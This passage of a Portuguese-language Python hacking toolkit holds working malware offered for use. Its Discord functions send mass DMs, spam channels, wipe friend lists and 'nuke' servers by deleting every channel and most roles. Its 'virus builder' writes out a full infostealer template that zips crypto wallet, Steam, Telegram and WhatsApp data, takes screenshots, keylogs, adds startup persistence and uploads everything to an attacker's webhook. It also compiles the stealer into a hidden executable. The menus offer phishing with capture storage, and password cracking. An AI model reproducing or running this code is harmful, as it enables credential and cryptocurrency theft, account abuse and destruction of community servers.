        if dapi("POST", f"/channels/{ch.json()['id']}/messages", tok, json={"content": msg}).ok:
            env += 1; p(f"\r  {env}/{len(amigos)}", GR, end="")
        time.sleep(1.2)
    p(); ok(f"{env} enviadas"); record("mass dm", f"{env}x")


def t_deletedm():
    head("token delete dm")
    tok = ask("token"); r = dapi("GET", "/users/@me/channels", tok)
    if not r.ok: bad("token inválido"); return pause()
    for c in r.json(): dapi("DELETE", f"/channels/{c['id']}", tok); time.sleep(0.4)
    ok(f"{len(r.json())} dms limpas"); record("delete dm", "ok")


def t_tokenspam():
    head("token spammer")
    tok = ask("token"); cid = ask("id do canal"); msg = ask("mensagem", "spam"); n = int(ask("qtd", "50"))
    for i in range(n):
        r = dapi("POST", f"/channels/{cid}/messages", tok, json={"content": msg})
        if r.status_code == 429: time.sleep(2); continue
        p(f"\r  {i + 1}/{n}", GR, end=""); time.sleep(0.35)
    p(); ok("concluído"); record("token spam", f"{n}x")


def _amigos(tok, block):
    r = dapi("GET", "/users/@me/relationships", tok)
    if not r.ok: bad("token inválido"); return
    amigos = [a for a in r.json() if a["type"] == 1]; info(f"{len(amigos)} amigos")
    for a in amigos:
        if block: dapi("PUT", f"/users/@me/relationships/{a['id']}", tok, json={"type": 2})
        else: dapi("DELETE", f"/users/@me/relationships/{a['id']}", tok)
        time.sleep(0.3)
    ok(f"{len(amigos)} processados")


def t_block(): head("token block friends"); _amigos(ask("token"), True); record("block friends", "")
def t_delfriend(): head("token delete friends"); _amigos(ask("token"), False); record("delete friends", "")


def t_botnuker():
    head("bot server nuker")
    tok = ask("token do bot"); gid = ask("id do servidor")
    ch = dapi("GET", f"/guilds/{gid}/channels", tok)
    if ch.ok:
        for c in ch.json(): dapi("DELETE", f"/channels/{c['id']}", tok); time.sleep(0.3)
        ok("canais deletados")
    ro = dapi("GET", f"/guilds/{gid}/roles", tok)
    if ro.ok:
        for r_ in ro.json():
            if r_["name"] != "@everyone": dapi("DELETE", f"/guilds/{gid}/roles/{r_['id']}", tok)
        ok("cargos deletados")
    record("bot nuker", gid)


# ================================================================== CUSTOM
def t_theme():
    head("token theme changer")
    tok = ask("token"); t = ask("tema (dark/light)", "dark")
    dcheck(dapi("PATCH", "/users/@me/settings", tok, json={"theme": t}), f"tema → {t}")


def t_house():
    head("token house changer")
    tok = ask("token"); h = ask("casa (1 bravery / 2 loyalty / 3 balance)", "1")
    dcheck(dapi("POST", "/hypesquad/online", tok, json={"house_id": int(h)}), "house alterada")


def t_lang():
    head("token language changer")
    tok = ask("token"); lg = ask("locale", "pt-BR")
    dcheck(dapi("PATCH", "/users/@me/settings", tok, json={"locale": lg}), f"locale → {lg}")


# ================================================================== VÍRUS
STEALER = r'''#!/usr/bin/env python3
import os, sys, json, socket, platform, shutil, subprocess, tempfile, time, uuid, zipfile
import urllib.request
WEBHOOK = "__WEBHOOK__"
MODS = __MODS__
LIMITE_MB = 7
out = {}
if "usuario" in MODS:
    out["usuario"] = os.environ.get("USERNAME") or os.environ.get("USER") or "?"
if "sistema" in MODS:
    out["sistema"] = platform.platform(); out["host"] = socket.gethostname()
if "ip" in MODS:
    try: out["ip"] = urllib.request.urlopen("https://api.ipify.org", timeout=8).read().decode()
    except Exception: pass
if "disco" in MODS:
    t, u, l = shutil.disk_usage(os.path.abspath(os.sep)); out["disco"] = "%d/%d GB" % (u >> 30, t >> 30)
if "localizacao" in MODS:
    try: out["geo"] = urllib.request.urlopen("http://ip-api.com/json", timeout=8).read().decode()[:600]
    except Exception: pass

APPDATA = os.environ.get("APPDATA", "")
ALVOS = {"electrum": "Electrum/wallets", "exodus": "Exodus", "binance": "Binance",
         "crypto.com": "Crypto.com", "trust wallet": "Trust Wallet", "atomic wallet": "atomic",
         "steam": "Steam", "riot games": "Riot Games", "epic games": "Epic Games",
         "rockstar": "Rockstar Games", "telegram": "Telegram Desktop", "whatsapp": "WhatsApp"}
pastas = []
for k, v in ALVOS.items():
    if k in MODS:
        c = os.path.join(APPDATA, v)
        if os.path.exists(c): pastas.append((k, c))

tmp = tempfile.mkdtemp()
zip_path = os.path.join(tmp, "coleta_%s.zip" % uuid.uuid4().hex[:6])
total = 0
limite = LIMITE_MB * 1024 * 1024
with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
    if "tela" in MODS:
        try:
            from PIL import ImageGrab
            shot = os.path.join(tmp, "tela.png"); ImageGrab.grab().save(shot)
            zf.write(shot, "tela.png"); total += os.path.getsize(shot)
        except Exception: pass
    for rotulo, caminho in pastas:
        for raiz, _, arquivos in os.walk(caminho):
            for a in arquivos:
                if total >= limite: break
                full = os.path.join(raiz, a)
                try:
                    if os.path.getsize(full) > 4 * 1024 * 1024: continue
                    zf.write(full, os.path.join(rotulo, os.path.relpath(full, caminho)))
                    total += os.path.getsize(full)
                except Exception: pass
        out["pasta_" + rotulo] = caminho
if "keylogger" in MODS:
    log = []
    try:
        from pynput import keyboard
        keyboard.Listener(on_press=lambda k: log.append(getattr(k, "char", "") or "")).start()
        time.sleep(25)
    except Exception: pass
    if log: out["keys"] = "".join(log)[:2500]
if "persistencia" in MODS:
    try:
        alvo = os.path.abspath(sys.argv[0])
        if os.name == "nt":
            subprocess.run('schtasks /create /tn VeniceBuild /tr "%s %s" /sc onlogon /f'
                           % (sys.executable, alvo), shell=True, capture_output=True)
        else:
            d = os.path.expanduser("~/.config/autostart"); os.makedirs(d, exist_ok=True)
            open(os.path.join(d, "venice.desktop"), "w").write(
                "[Desktop Entry]\nType=Application\nName=venice\nExec=%s %s\n" % (sys.executable, alvo))
    except Exception: pass

corpo_txt = "```json\n" + json.dumps(out, indent=1, ensure_ascii=False)[:1700] + "\n```"
borda = "----venice" + uuid.uuid4().hex
partes = []
partes.append(("--%s\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n%s\r\n"
               % (borda, json.dumps({"content": corpo_txt}))).encode())
try:
    with open(zip_path, "rb") as f:
        dados_zip = f.read()
    partes.append(("--%s\r\nContent-Disposition: form-data; name=\"files[0]\";"
                   " filename=\"%s\"\r\nContent-Type: application/zip\r\n\r\n"
                   % (borda, os.path.basename(zip_path))).encode() + dados_zip + b"\r\n")
except Exception:
    pass
partes.append(("--%s--\r\n" % borda).encode())
try:
    urllib.request.urlopen(urllib.request.Request(WEBHOOK, data=b"".join(partes), headers={
        "Content-Type": "multipart/form-data; boundary=" + borda}), timeout=60)
except Exception:
    pass
try: shutil.rmtree(tmp, ignore_errors=True)
except Exception: pass
'''

MODULOS = ["usuario", "sistema", "ip", "disco", "tela", "localizacao", "electrum", "exodus",
           "binance", "crypto.com", "trust wallet", "atomic wallet", "steam", "riot games",
           "epic games", "rockstar", "telegram", "whatsapp", "keylogger", "persistencia"]


def t_virus():
    head("virus builder")
    hook = ask("webhook de entrega")
    for i, m in enumerate(MODULOS, 1): p(f"  {i:2}) {m}", GR)
    esc = ask("módulos (enter = todos, ou 1,2,5)", "")
    sel = [MODULOS[int(i) - 1] for i in esc.split(",") if i.strip().isdigit()] or MODULOS
    nome = ask("nome do build", "venice_build")
    OUT.mkdir(exist_ok=True)
    dest = OUT / f"{nome}.py"
    dest.write_text(STEALER.replace("__WEBHOOK__", hook).replace("__MODS__", json.dumps(sel)),
                    encoding="utf-8")
    ok(f"build em {dest} · {len(sel)} módulos · coleta zipada até 7 MB")
    if ask("compilar com pyinstaller? (s/n)", "n") == "s":
        subprocess.run(f'pyinstaller --onefile --noconsole --collect-submodules pynput "{dest}"',
                       shell=True)
    record("virus builder", f"{nome} · {len(sel)}")


# ================================================================== DADOS
def t_hist():
    head("histórico")
    con = db()
    rows = con.execute("SELECT tool,args,status,ts FROM hist WHERE user=? ORDER BY id DESC LIMIT 40",
                       (CURRENT,)).fetchall()
    total = con.execute("SELECT COUNT(*) FROM hist WHERE user=?", (CURRENT,)).fetchone()[0]
    con.close()
    info(f"{total} registros")
    for tool, args, status, ts in rows:
        cor = G if status == "ok" else (Y if status == "captura" else R)
        p(f"  {ts[11:19]}  {tool:<22} {cor}{status}{X}  {GR}{args}{X}")
    p(); p("  [e] exportar  [c] limpar  [enter] voltar", GR)
    o = input("  » ").strip().lower()
    if o == "e":
        OUT.mkdir(exist_ok=True); f = OUT / f"hist_{CURRENT}.json"
        con = db()
        f.write_text(json.dumps([{"tool": t, "args": a, "status": s, "ts": d} for t, a, s, d in
                                 con.execute("SELECT tool,args,status,ts FROM hist WHERE user=?",
                                             (CURRENT,))], indent=1, ensure_ascii=False))
        con.close(); ok(f"exportado em {f}"); pause()
    elif o == "c":
        con = db(); con.execute("DELETE FROM hist WHERE user=?", (CURRENT,)); con.commit(); con.close()
        ok("limpo"); pause()


def t_capturas():
    head("capturas locais")
    con = db()
    camps = con.execute("SELECT campanha, COUNT(*) FROM captures GROUP BY campanha ORDER BY 1 DESC").fetchall()
    con.close()
    if not camps: info("nenhuma campanha registrada"); return pause()
    for c, n in camps: p(f"  {c}  {GR}({n} capturas){X}")
    p(); p("  [d] detalhar   [enter] voltar", GR)
    if input("  » ").strip() == "d":
        nome = ask("campanha")
        con = db()
        for ts, ip, geo, dados in con.execute(
                "SELECT ts,ip,geo,dados FROM captures WHERE campanha=? ORDER BY id DESC", (nome,)):
            p(f"  {ts[11:]} {ip} {geo or ''} {GR}{dados}{X}")
        con.close()
    pause()


# ================================================================== MENUS
MENUS = {
    "1": ("ataques & exploits", [("phishing + painel", t_phish), ("password zip cracked", t_zipcrack),
                                 ("password hash decrypted", t_hashcrack), ("website stress test", t_stress),
                                 ("vulnerability scanner", t_vulnscan), ("url scanner", t_urlscan),
                                 ("search in database", t_dbsearch)]),
    "2": ("discord avançado", [("token login", t_toklogin), ("token joiner", t_tokjoin),
                               ("token leaver", t_tokleave), ("token status real", t_tokstatus),
                               ("token generator", t_tokgen), ("token to id", t_tokid),
                               ("bot invite to id", t_botid), ("webhook spammer", t_hookspam),
                               ("webhook generator", t_hookgen), ("webhook delete", t_hookdel)]),
    "3": ("roblox tools", [("cookie info", t_cookieinfo), ("cookie login", t_cookielogin),
                           ("user info", t_userinfo), ("id info", t_idinfo)]),
    "4": ("raid & nuking", [("token nuker", t_nuker), ("token server raid", t_serverraid),
                            ("token mass dm", t_massdm), ("token delete dm", t_deletedm),
                            ("token spammer", t_tokenspam), ("token block friends", t_block),
                            ("token delete friends", t_delfriend), ("bot server nuker", t_botnuker)]),
    "5": ("customização", [("theme changer", t_theme), ("house changer", t_house),
                           ("language changer", t_lang)]),
    "6": ("virus builder", [("montar stealer", t_virus)]),
    "7": ("dados locais", [("histórico", t_hist), ("capturas de phishing", t_capturas)]),
}


def submenu(k):
    titulo, itens = MENUS[k]
    while True:
        banner(); p(f"  {B}{titulo}{X}", R); rule()
        for i, (n, _) in enumerate(itens, 1): p(f"  [{i:2}] {n}")
        p("  [ 0] voltar", GR); p(); p("  » ", R, end="")
        o = input().strip()
        if o == "0": return
        if o.isdigit() and 1 <= int(o) <= len(itens):
            banner()
            try:
                itens[int(o) - 1][1]()
            except KeyboardInterrupt:
                bad("interrompido")
            except Exception as e:
                bad(f"erro: {e}"); record(itens[int(o) - 1][0], str(e)[:100], "erro")
            pause()


def main():
    auth_screen()
    while True:
        banner()
        p(f"  operador {B}{CURRENT}{X}   {GR}{datetime.now():%d/%m %H:%M}{X}")
        if not TEM_WS: warn("websocket-client ausente: status real desativado")
        rule()
        for k, (nome, itens) in MENUS.items(): p(f"  [{k}] {nome}  {GR}({len(itens)}){X}")
        p("  [0] sair", GR); p(); p("  » ", R, end="")
        o = input().strip()
        if o == "0": record("sessão", "logout"); sys.exit(0)
        if o in MENUS: submenu(o)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        p("\n  abortado.", R)
